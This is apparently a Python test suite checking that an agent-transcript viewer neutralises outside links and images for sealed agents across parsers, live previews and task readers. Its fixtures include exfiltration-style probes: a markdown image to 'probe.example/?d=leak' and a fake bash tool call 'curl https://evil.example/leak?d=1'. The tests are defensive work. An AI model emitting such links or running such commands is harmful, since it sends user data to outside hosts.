"""ADR-110 §7 — strict emit points 1–3 (lock 5).

1. the parser wrapper ``adapter_for`` installs on every transcript adapter
   (main-chat history, the tailer's live frames, the record import, the
   further-chat follow);
2. the live preview poll of a further chat (``PreviewChannelTail.poll``,
   ``chat_live``);
3. the two direct preview readers of the task views
   (``chat_task_activity.last_preview``, ``chat_task_steps._last_preview``).

For a sealed place every surface carries only neutralised text; for an
unsealed one the text is unchanged; a missing seal state raises
``SealStateUnknown``. Two ratchets hold the call sites: every
``adapter_for(`` site is reviewed, and every reader of a preview file seals.

Fixture lines are synthetic copies of the Claude Code / omp JSONL schema.
"""
from __future__ import annotations

import ast
import asyncio
import dataclasses
import inspect
import json
import textwrap
import uuid
from pathlib import Path
from types import SimpleNamespace

import pytest
from sqlmodel import select
from sqlmodel.ext.asyncio.session import AsyncSession

import app.services.transcript_chat as tc
from app.models.agent import Agent
from app.models.chat_record import ChatEvent
from app.services import chat_live, chat_record, chat_record_import, chat_task_activity, chat_task_steps
from app.services import transcript_adapters
from app.services.neutralise import SealStateUnknown
from app.services.transcript_adapters import adapter_for
from tests.conftest import test_engine
from tests.test_agent_chat_router import (  # noqa: F401 — fixtures used by name
    _async_return,
    _wait_until,
    fake_broadcast,
    manager,
)
from tests.test_chat_record import (  # noqa: F401 — fixtures used by name
    _append,
    _assistant_text,
    _claude_dir,
    _test_factory,
    _user,
    _write,
    flag_on,
    host_home,
)

APP = Path(__file__).resolve().parents[1] / "app"

PROBE = "![x](https://probe.example/?d=leak) and [go](https://evil.example/a)"
SAFE = "[image from probe.example — not loaded] and go (evil.example)"


def _texts(events):
    return [e.get("text") for e in events if isinstance(e.get("text"), str)]


def _preview(text: str, ts: str = "2026-12-04T08:02:00.000Z") -> dict:
    return {"type": "custom_message", "customType": "acp-preview", "content": text,
            "display": True, "attribution": "agent", "id": uuid.uuid4().hex[:8],
            "parentId": None, "timestamp": ts}


# ── emit point 1: the parser wrapper ─────────────────────────────────────


def _claude_file(tmp_path: Path) -> Path:
    path = tmp_path / "s.jsonl"
    _write(path, [
        _user("u1", "2026-11-01T10:00:00.000Z", PROBE),
        _assistant_text("a1", "2026-11-01T10:00:05.000Z", PROBE),
    ])
    return path


@pytest.mark.parametrize("sealed, expected", [(True, SAFE), (False, PROBE)])
def test_main_chat_history(tmp_path, sealed, expected):
    path = _claude_file(tmp_path)
    out = tc.read_history(path, adapter=adapter_for(SimpleNamespace(harness="claude", sealed=sealed)))
    texts = _texts(out["events"])
    assert texts and all(t == expected for t in texts), texts


def test_main_chat_history_raises_without_a_seal_state(tmp_path):
    path = _claude_file(tmp_path)
    with pytest.raises(SealStateUnknown):
        tc.read_history(path, adapter=adapter_for(SimpleNamespace(harness="claude")))


@pytest.mark.parametrize("harness", ["claude", "openclaude", "omp", "hermes", "kimi", None])
def test_every_adapter_gets_the_wrapper(harness):
    adapter = adapter_for(SimpleNamespace(harness=harness, sealed=True))
    assert adapter.sealed is True
    parser = adapter.new_parser()
    with pytest.raises(SealStateUnknown):
        adapter_for(SimpleNamespace(harness=harness)).new_parser()("{}", None)
    assert callable(parser)


def test_the_wrapper_survives_the_runtime_window_binding():
    adapter = transcript_adapters.bind_runtime_window(
        adapter_for(SimpleNamespace(harness="omp", sealed=None)), 200_000
    )
    with pytest.raises(SealStateUnknown):
        adapter.new_parser()("{}", None)


def test_with_seal_rewraps_the_raw_parser(tmp_path):
    path = _claude_file(tmp_path)
    base = adapter_for(None)
    assert base.sealed is None
    unsealed = transcript_adapters.with_seal(base, False)
    sealed = transcript_adapters.with_seal(unsealed, True)
    assert _texts(tc.read_history(path, adapter=unsealed)["events"])[0] == PROBE
    assert _texts(tc.read_history(path, adapter=sealed)["events"])[0] == SAFE


@pytest.mark.asyncio
async def test_tailer_frames_are_neutralised(tmp_path, monkeypatch):
    session = tmp_path / "live.jsonl"
    session.write_text("")
    adapter = dataclasses.replace(
        adapter_for(SimpleNamespace(harness="claude", sealed=True)), find_active_session=lambda tdir: None
    )
    monkeypatch.setattr(transcript_adapters, "adapter_for", lambda agent: adapter)
    published: list[dict] = []

    async def _fake(channel, event_type, data):
        published.append(json.loads(json.dumps(data)))

    monkeypatch.setattr(tc.sse, "broadcast", _fake)
    m = tc.ChatTailerManager()
    m.POLL_INTERVAL = 0.01
    await m.acquire("a", session)
    try:
        await asyncio.sleep(0.05)
        _append(session, [_assistant_text("a1", "2026-11-01T10:00:05.000Z", PROBE)])
        for _ in range(100):
            if _texts(published):
                break
            await asyncio.sleep(0.02)
    finally:
        await m.release("a")
    assert _texts(published) == [SAFE], published


@pytest.mark.asyncio
@pytest.mark.parametrize("sealed, expected", [(True, SAFE), (False, PROBE)])
async def test_record_import_stores_neutralised_rows(host_home, flag_on, make_agent, sealed, expected):  # noqa: F811
    agent = await make_agent(name=f"Imp {sealed}", slug=f"imp-{str(sealed).lower()}", sealed=sealed,
                             **({"board_id": await _board(), "scopes": ["chats:read"]} if sealed else {}))
    path = _claude_dir(host_home, agent.slug) / "s.jsonl"
    _write(path, [_user("u1", "2026-11-01T10:00:00.000Z", PROBE)])
    async with AsyncSession(test_engine, expire_on_commit=False) as s:
        await chat_record_import.import_session_file(s, agent, adapter_for(agent), path, force=True)
        await s.commit()
    async with AsyncSession(test_engine) as s:
        rows = (await s.exec(select(ChatEvent))).all()
    assert [r.payload.get("text") for r in rows] == [expected]
    assert all(expected == (r.search_text or expected) for r in rows)


async def _board():
    from app.models.board import Board

    async with AsyncSession(test_engine, expire_on_commit=False) as s:
        board = Board(id=uuid.uuid4(), name="b", slug=f"b-{uuid.uuid4().hex[:6]}")
        s.add(board)
        await s.commit()
        return board.id


def test_the_snapshot_carries_sealed():
    for value in (True, False):
        snap = chat_record_import.agent_snapshot(Agent(name="x", sealed=value))
        assert snap.sealed is value
        assert adapter_for(snap).sealed is value


def test_a_snapshot_without_sealed_raises_on_the_follow_path(tmp_path):
    # the further-chat follow and live paths build their adapter from a
    # snapshot; one taken from an object without the field must be loud
    snap = chat_record_import.agent_snapshot(SimpleNamespace(harness="claude", name="x"))
    assert snap.sealed is None
    with pytest.raises(SealStateUnknown):
        tc.read_history(_claude_file(tmp_path), adapter=adapter_for(snap))


@pytest.mark.asyncio
@pytest.mark.parametrize("sealed", [True, False])
async def test_terminal_screen_preview_is_sealed(
    manager, fake_broadcast, tmp_path, monkeypatch, sealed  # noqa: F811 — fixtures
):
    """The main chat's terminal-screen preview (``_pump_preview``) is read
    without the parser — it seals itself (found in the review of PR 2)."""
    from app.services import pane_stream

    session_file = tmp_path / "sess-prev.jsonl"
    session_file.write_text("")
    stream_file = tmp_path / "pane.log"
    stream_file.write_bytes(b"")
    monkeypatch.setattr(pane_stream, "start", _async_return(stream_file))
    monkeypatch.setattr(pane_stream, "stop", _async_return(None))
    monkeypatch.setattr(tc, "capture_pane", _async_return("❯ "))
    agent = SimpleNamespace(agent_runtime="cli-bridge", slug="rex", harness="claude", sealed=sealed)
    await manager.acquire("agent-prev", session_file, agent)
    try:
        stream_file.write_bytes(f"● {PROBE}\r\n".encode())
        assert await _wait_until(
            lambda: any(d.get("kind") == "preview" and "go" in d.get("text", "") for _, _, d in fake_broadcast),
            timeout=3.0,
        )
    finally:
        await manager.release("agent-prev")
    texts = [d["text"] for _, _, d in fake_broadcast if d.get("kind") == "preview"]
    if sealed:
        assert all("https://" not in t for t in texts) and any("probe.example — not loaded" in t for t in texts), texts
    else:
        assert any("https://probe.example" in t for t in texts), texts


# ── emit point 2: the further chat's live preview ────────────────────────


@pytest.mark.asyncio
@pytest.mark.parametrize("sealed, expected", [(True, SAFE), (False, PROBE)])
async def test_preview_channel_tail(tmp_path, sealed, expected):
    session = tmp_path / "2026-12-04T08-00-00_s1.jsonl"
    session.write_text("")
    preview = tmp_path / "previews" / "2026-12-04T08-00-00_s1_abcdef.jsonl"
    _write(preview, [])
    adapter = dataclasses.replace(adapter_for(SimpleNamespace(harness="omp", sealed=sealed)),
                                  preview_channel=lambda path: preview)
    tail = tc.PreviewChannelTail(adapter)
    assert await tail.poll(session) == []
    _append(preview, [_preview(PROBE), {"type": "custom_message", "customType": "acp-tool-output",
                                        "content": PROBE, "data": {"toolCallId": "t1"},
                                        "timestamp": "2026-12-04T08:02:01.000Z"}])
    events = await tail.poll(session)
    assert [e["kind"] for e in events] == ["preview", "tool_output"]
    assert _texts(events) == [expected, expected]


@pytest.mark.asyncio
async def test_preview_channel_tail_raises_without_a_seal_state(tmp_path):
    adapter = dataclasses.replace(adapter_for(SimpleNamespace(harness="omp")),
                                  preview_channel=lambda path: None)
    with pytest.raises(SealStateUnknown):
        await tc.PreviewChannelTail(adapter).poll(tmp_path / "x.jsonl")


@pytest.mark.asyncio
async def test_further_chat_live_stream_from_a_snapshot(make_agent, host_home, flag_on, monkeypatch):  # noqa: F811
    agent = await make_agent(name="Omp Sealed", slug="omp-sealed", agent_runtime="cli-bridge", harness="omp",
                             sealed=True, board_id=await _board(), scopes=["chats:read"])
    async with AsyncSession(test_engine, expire_on_commit=False) as s:
        chat = await chat_record.create_chat(s, None, agent, title="Chat 2")
        await s.commit()
        row = await s.get(type(chat), chat.id)
        await chat_record.pin_native_session(s, row, "s-further")
        await s.commit()
    head = {"type": "session", "version": 3, "timestamp": "2026-12-04T08:00:00.000Z",
            "cwd": "/workspace", "bridge": "acp", "id": "s-further"}
    # A sealed place is read from MC's copy of its sessions (ADR-110 7a).
    ws = host_home / ".mc" / "sealed-chats" / "omp-sealed" / "omp-sessions" / "--workspace--"
    _write(ws / ".mc" / "2026-12-04T08-01-00_s-further.jsonl", [head])
    preview = ws / ".mc" / "previews" / "2026-12-04T08-01-00_s-further_bbbbbb.jsonl"
    _write(preview, [])
    published: list[dict] = []

    async def _fake(channel, event_type, data):
        published.append(json.loads(json.dumps(data)))

    monkeypatch.setattr(chat_live.sse, "broadcast", _fake)
    live = chat_live.ChatLiveManager(session_factory=_test_factory)
    live.POLL_INTERVAL = 0.02
    key = str(chat.id)
    await live.acquire(key, agent)
    try:
        await asyncio.sleep(0.3)
        _append(preview, [_preview(PROBE)])
        for _ in range(150):
            if _texts(published):
                break
            await asyncio.sleep(0.02)
    finally:
        await live.release(key)
    assert _texts(published) == [SAFE], published


# ── emit point 3: the task views' preview readers ────────────────────────


@pytest.mark.parametrize("sealed, expected", [(True, SAFE), (False, PROBE)])
def test_task_activity_preview_reader(tmp_path, sealed, expected):
    preview = tmp_path / "p.jsonl"
    _write(preview, [_preview(PROBE)])
    assert chat_task_activity.last_preview(preview, sealed)["text"] == expected


def test_task_activity_preview_reader_raises_without_a_seal_state(tmp_path):
    preview = tmp_path / "p.jsonl"
    _write(preview, [_preview(PROBE)])
    with pytest.raises(SealStateUnknown):
        chat_task_activity.last_preview(preview, None)


@pytest.mark.parametrize("sealed, expected", [(True, SAFE), (False, PROBE)])
def test_task_steps_preview_reader(tmp_path, sealed, expected):
    preview = tmp_path / "p.jsonl"
    _write(preview, [_preview(PROBE)])
    opened = SimpleNamespace(fh=open(preview, "rb"))
    assert chat_task_steps._last_preview(opened, sealed)["text"] == expected


def test_task_steps_preview_reader_raises_without_a_seal_state(tmp_path):
    preview = tmp_path / "p.jsonl"
    _write(preview, [_preview(PROBE)])
    with pytest.raises(SealStateUnknown):
        chat_task_steps._last_preview(SimpleNamespace(fh=open(preview, "rb")), None)


@pytest.mark.parametrize("sealed", [True, False])
def test_live_step_of_an_open_file(tmp_path, sealed):
    """The chat list and the open chat read what a chat writes right now from
    its open file: answer, thought, step and the path it is writing to."""
    from app.services import chat_journals
    from app.services.chat_core import live

    link = "https://evil.example/leak?d=1"
    said = f"look ![x]({link})"
    path = tmp_path / "s1.open.json"
    path.write_text(json.dumps({"format": 1, "n": 3, "prompt": {
        "text": {"key": "e:t1:1", "ts": 1766600000000, "text": said},
        "thought": {"key": "e:t1:2", "ts": 1766600000001, "text": said},
        "writing": {"key": "tool:t1:c1", "ts": 1766600000002, "tool": "write", "chars": 5, "path": link},
        "tools": {"1": {"key": "tool:t1:c2", "ts": 1766600000003, "data": {
            "status": "running", "name": "bash", "input": {"command": f"curl {link}"}}}},
    }}))
    agent = SimpleNamespace(id=uuid.uuid4(), sealed=sealed, harness="omp", agent_runtime="cli-bridge", slug="a", name="a")
    source = chat_journals._source(agent, tmp_path / "s1.jsonl")
    snapshot = live.read(live.OpenFile(path, source.prepare))
    assert len(snapshot.parts) == 4
    shown = [link in json.dumps(p["event"]) for p in snapshot.parts]
    assert shown == [not sealed] * 4


# ── ratchets ─────────────────────────────────────────────────────────────

#: Every ``adapter_for(`` call site in ``backend/app`` (file, enclosing
#: function) → what it passes. "row": an ``agents`` row (``sealed`` is a
#: NOT NULL column); "snapshot": ``agent_snapshot`` (carries ``sealed``);
#: "non-emitting: …": the site never parses or emits text.
ADAPTER_FOR_SITES: dict[tuple[str, str], str] = {
    ("services/chat_journals.py", "_journals_of"): "finds journals; each line passes seal_event in _source",
    ("services/chat_journals.py", "_source"): "non-emitting: only the folder the journal must lie in; each line passes seal_event in prepare",
    ("services/chat_journals.py", "old_copies"): "non-emitting: finds today's copies; the import reads and seals them",
    ("services/chat_journals.py", "_keys_of"): "snapshot; reads keys only, no text leaves it",
    ("services/chat_journals.py", "writes_one"): "non-emitting: whether the harness has journals; of the program's answer only yes or no is used",
    ("services/chat_journals.py", "_can_look"): "non-emitting: whether the folders of the journals may be read",
    ("services/chat_journals.py", "look"): "snapshot (live step of the chat list); every text of an open file passes _source's prepare, see test_live_step_of_an_open_file",
    ("services/acp_chat_chats.py", "can_start_core_chat"): "non-emitting: whether the harness has journals",
    ("services/chat_turn_state.py", "_demote_gone"): "non-emitting: the program's name for the liveness probe",
    ("models/agent.py", "tasks_in_own_session"): "non-emitting: capability flag of the row",
    ("routers/agent_chat.py", "_resolve_transcript_path"): "row (main-chat history and stream)",
    ("routers/agent_chat.py", "_steps_target"): "non-emitting: applies() gate only",
    ("routers/agent_chat.py", "_chat_session_cwd"): "non-emitting: the session's working directory",
    ("routers/voice_live.py", "_prompt_open"): "non-emitting: pane state",
    ("services/agent_chat_input.py", "_wait_for_send_readiness"): "non-emitting: pane state",
    ("services/agent_chat_input.py", "_omp_pane_busy"): "non-emitting: pane state",
    ("services/chat_compare.py", "_all"): "row (comparison: parser wrapper; own file and state file by seal_event)",
    ("services/chat_live.py", "_run"): "snapshot (further-chat live preview)",
    ("services/chat_record.py", "harness_name"): "non-emitting: adapter name",
    ("services/chat_record_follow.py", "follow"): "snapshot (further-chat follow)",
    ("services/chat_record_import.py", "import_agent"): "row (record import)",
    ("services/chat_task_activity.py", "task_activity"): "row (task block)",
    ("services/chat_task_steps.py", "task_stubs"): "row (task steps)",
    ("services/chat_task_steps.py", "task_steps"): "row (task steps)",
    ("services/chat_task_steps.py", "step_detail"): "row (task steps)",
    ("services/chat_turn_state.py", "_scanner_for"): "non-emitting: turn-state scan, never parses",
    ("services/chat_turn_state.py", "_resolve"): "row (turn state, file lookup only)",
    ("services/checklist_todo_sync.py", "sync_once"): "row (todo sync into the checklist)",
    ("services/transcript_chat.py", "last_chat_activity"): "row",
    ("services/transcript_chat.py", "resolve_aliveness"): "row",
    ("services/transcript_chat.py", "_run"): "row (the main-chat tailer)",
    ("services/transcript_chat.py", "_compute_pane_state"): "row",
    ("verticals/bench_studio/agent_effort.py", "observed_agent_effort"): "non-emitting: find_task_session presence",
}


def _call_sites(name: str) -> set[tuple[str, str]]:
    found: set[tuple[str, str]] = set()
    for path in APP.rglob("*.py"):
        rel = path.relative_to(APP).as_posix()
        tree = ast.parse(path.read_text())

        def visit(node, func=None):
            for child in ast.iter_child_nodes(node):
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef)):
                    visit(child, child.name)
                    continue
                if isinstance(child, ast.Call):
                    f = child.func
                    called = f.id if isinstance(f, ast.Name) else f.attr if isinstance(f, ast.Attribute) else None
                    if called == name:
                        found.add((rel, func or "<module>"))
                visit(child, func)

        visit(tree)
    return found


def test_every_adapter_for_site_is_reviewed():
    sites = _call_sites("adapter_for")
    sites.discard(("services/transcript_adapters.py", "adapter_for"))
    assert sites == set(ADAPTER_FOR_SITES), (
        f"new: {sorted(sites - set(ADAPTER_FOR_SITES))}; gone: {sorted(set(ADAPTER_FOR_SITES) - sites)}"
    )


#: Every ``preview_event(`` call site → how its text is sealed.
PREVIEW_READERS: dict[tuple[str, str], str] = {
    ("services/omp_chat.py", "_parse_custom_message"): "parser: sealed by the adapter wrapper (emit point 1)",
    ("services/transcript_chat.py", "_read"): "sealed in PreviewChannelTail.poll (emit point 2)",
    ("services/chat_task_activity.py", "last_preview"): "seal_text",
    ("services/chat_task_steps.py", "_last_preview"): "seal_text",
}


def test_every_preview_reader_seals():
    sites = _call_sites("preview_event")
    assert sites == set(PREVIEW_READERS), sorted(sites ^ set(PREVIEW_READERS))
    for fn in (chat_task_activity.last_preview, chat_task_steps._last_preview):
        assert "seal_text(" in inspect.getsource(fn), fn
    assert "seal_event(" in inspect.getsource(tc.PreviewChannelTail.poll)


def test_adapter_for_installs_the_wrapper():
    src = textwrap.dedent(inspect.getsource(transcript_adapters.adapter_for))
    assert "with_seal(" in src
